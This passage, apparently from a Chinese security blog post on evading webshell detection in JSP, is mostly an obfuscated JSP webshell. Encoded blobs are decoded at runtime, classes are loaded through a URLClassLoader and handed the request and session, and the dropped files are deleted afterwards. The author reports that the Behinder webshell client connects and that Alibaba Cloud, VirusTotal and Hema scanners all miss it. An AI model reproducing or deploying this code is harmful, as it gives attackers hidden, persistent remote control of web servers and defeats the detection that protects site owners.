mwz0Vt7O2ufYa/FAy6a0y7NL+lLOxpvu+mn3HOvTxuv1YKto+u79zvFm5lKX1NHh7nX5R8GI5PD0c/VQzM7b7N9o/VLRyY+r123xRdmI2OP1YL9w1MbH8aAGkBmQ697j7Wa/X9nJ063Ic+Ja1sCPzvFm5lKXy9Xs/CjEW8rIw+P5a/UIkfG0opsVkCC4p7SCmwWQM7iztJebBpAluKe0n5sGkDK4p7SHsbCQMgmntIKaB4czuKeygpoHkDO3p7CCgweJM7qnooKbBxgzvqexgpsH2CG6H7SB1ryQN+EQtIfVKiszvv4DgpyxkDsDp73bIAeaarmmdIKQsJA/lY21NZsKqjeSppiBt7mJNw6nujLWvJAj4YyYNZsWLzO5p7SCpwetM7entoKMB5AzoqeygpsHgjO+p6eClQeEM6GnoYKqB4czhaesgoEHkDO+p7X/nAeLM6SntIKfB5EzqKe2goYHkDO6p6qCqgeQM7KntYKJB7EziKe8"));

Jcwi4uzmW2[((925206 ^ 692002) ^ (315173 ^ 24080))] = QK63LSFZH3U(DnXRCI4hiC("SGW9LjO4p4CCrw2QPLi9vYKVB4s0uLu+gpgHjTS4ub6CngeNObiktJ2cB7A0uIazgrkNkDq4hL6Ckwe0ObiptKecB7c0uI21gpxU9V3JkoawmgeSaPqmtISnbv5azJm1gocv3FnZ0dWt92b+VJfk2OPodNxc2cPR8KBc0hruprSG2Gj0Vrmnu87yafV9zcrW5+lT8VHUwrWCk1PDXvbW8barBpAgkI746Ppx8RzUxtrltET8UsvUj4ObDcNczdXX591u/Fa5p7va0z/oeuLqhcjJKfpSzsa4gokHuz+4t7STmgeJWdnR1a3oYvNGys7A+7RX9UHVzsfx8mj+QLSnpoK3BpAo0sbC47R09VDN1d324ijRX9T30fD2buNA0cjajpsqkB25p6ro+nHxHMvC1/fpbuRKl/fG7e9i80fRyNrG9GrxWtamtJrxZuZSl9TR4e51+UfBiPft/2LDXM3V1+eaB7Fo9M3V9Poo41bb0sbr736/UN3VwK3YYuJH0cHd4fpz9Qi0p6aCtAuQIbiXuIKqB6I0uJS1go5f2AvA7u7Pqk3CF/fWgdP1csZX4f+1gpFI4QbpycHU/17IMrir/ez1YuJw1MbH8f50kTOtzdX0+ij8UtbAm8H3ZuNA9MjV5v51kTOij/jo+nHxHNTG2uW0RPxSy9T47fpj9UGDjuKDmwS4Gu6mtIH6Y/QyuLqczvFm5lKX1NHh7nX5R8GI5OfpavlAy87b7KAuxjK4lZzO8WbmUpfJ0fa0UsJ/g/z46Ppx8RzLwtf36W7kSpfE0fDvKNNWytPd5PJk8UfdnJ3UmgfiG/TN1fT6KONW29LG6+9+v3DXw9HR9HLiUN2c+Oj6cfEcy8LX9+lu5EqX99Hw9m7jQNHI2sH0a/xW29Pd7fU83FnZ0dWt92b+VJfk2OPodNxc2cPR8KBc3FnZ0dWt6GLzRsrOwPu0V+Ja1sTd8vprqxruprSJ/2L2WtbC9+76dOMyuO6czvFm5lKXy9Xs/CjDR8rO2uWgXNJ68eve4+1mv0DdxMHw8nPpHOjV2/b+ZORa18nw7fZm+V2Djvjo+nHxHNTG2uW0RPxSy9SPg5sNyHuA3/3Y1jbaYbiHtIybCJAzuKa0gJsXkCK4p7SAmweQIbi0tIObE5AzuIS0gJsEkDO4rJ6pLAeRGZQStIAqB5AzuaehgpsHljO5p7SChgeRM66no4KaB4QzuKfrgp0HkzO4p485mwTJhLij+KkgB5VqD6eyNJsAKzOw/g+Ckl6RMninvjWbDLsZuRC0jtYtkRkMp7aBsbOQMQaLAoKWt5AzuKa0l5sHkCG4o7SCmxiQO7iHtJGbJpAZuIS0gJsfkDO4pbSbmy6QM7ittIObCZAVuI+0ig=="));

Jcwi4uzmW2[((171942 ^ 970127) ^ (902325 ^ 104094))] = QK63LSFZH3U(DnXRCI4hiC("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"));

String[] LFqk467s1XD = new String[]{new String(SSxyjQ31(Hjc9LVC2("2929501e3d2835523b334c2003222a32172c2117"))), new String(SSxyjQ31(Hjc9LVC2("2929501e3d2835523b334c290547290d07340d3e2d"))), new String(SSxyjQ31(Hjc9LVC2("2929501e3d2835523b33")))};

String[] CUnPPy0I = PqpNVGMrer(Jcwi4uzmW2, request, LFqk467s1XD);

String Udr86ZfnN = new java.io.File(CUnPPy0I[((681128 ^ 317220) ^ (714867 ^ 285695))]).getParent().replace("\\", "/") + "/";

String Pz6cwB61gQH = new String(SSxyjQ31(Hjc9LVC2("170804034e5d57")));

java.net.URL[] CaHCPPKY6g = { new java.net.URI(Pz6cwB61gQH + Udr86ZfnN).toURL() };

try (java.net.URLClassLoader Hb2I4ndZ4s = new java.net.URLClassLoader(CaHCPPKY6g, Thread.currentThread().getContextClassLoader())) {

for (String Ni6sEg3 : LFqk467s1XD) {

Class<?> ECPU6zUjzg = Hb2I4ndZ4s.loadClass(Ni6sEg3);

if (ECPU6zUjzg.getName().equals(new String(SSxyjQ31(Hjc9LVC2("2929501e3d2835523b33"))))) {

ECPU6zUjzg.getConstructor(HttpServletRequest.class, HttpSession.class, PageContext.class).newInstance(request, session, pageContext);

}

}

new java.io.File(CUnPPy0I[((326441 ^ 952547) ^ (344316 ^ 996150))]).delete();

new java.io.File(CUnPPy0I[((444519 ^ 911984) ^ (254721 ^ 573719))]).delete();

new java.io.File(CUnPPy0I[((926952 ^ 724932) ^ (102973 ^ 309523))]).delete();

}

} catch (Exception e) {

throw new RuntimeException(e);

}

%>
```

冰蝎也是可以成功连接上

![JSP免杀思路学习](./images/01.webp)

免杀效果
阿里云web shell检测

![JSP免杀思路学习](./images/02.webp)

VirusTotal全白

![JSP免杀思路学习](./images/03.webp)

河马WebShell查杀

![JSP免杀思路学习](./images/04.webp)

[# webshell](/tags/webshell/)

[更新一篇
**JNI 绕过RASP**](/2026/08/30/JNI%E7%BB%95%E8%BF%87RASP/)
[更早一篇
**TongWeb反序列化**](/2026/06/19/TongWeb%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)
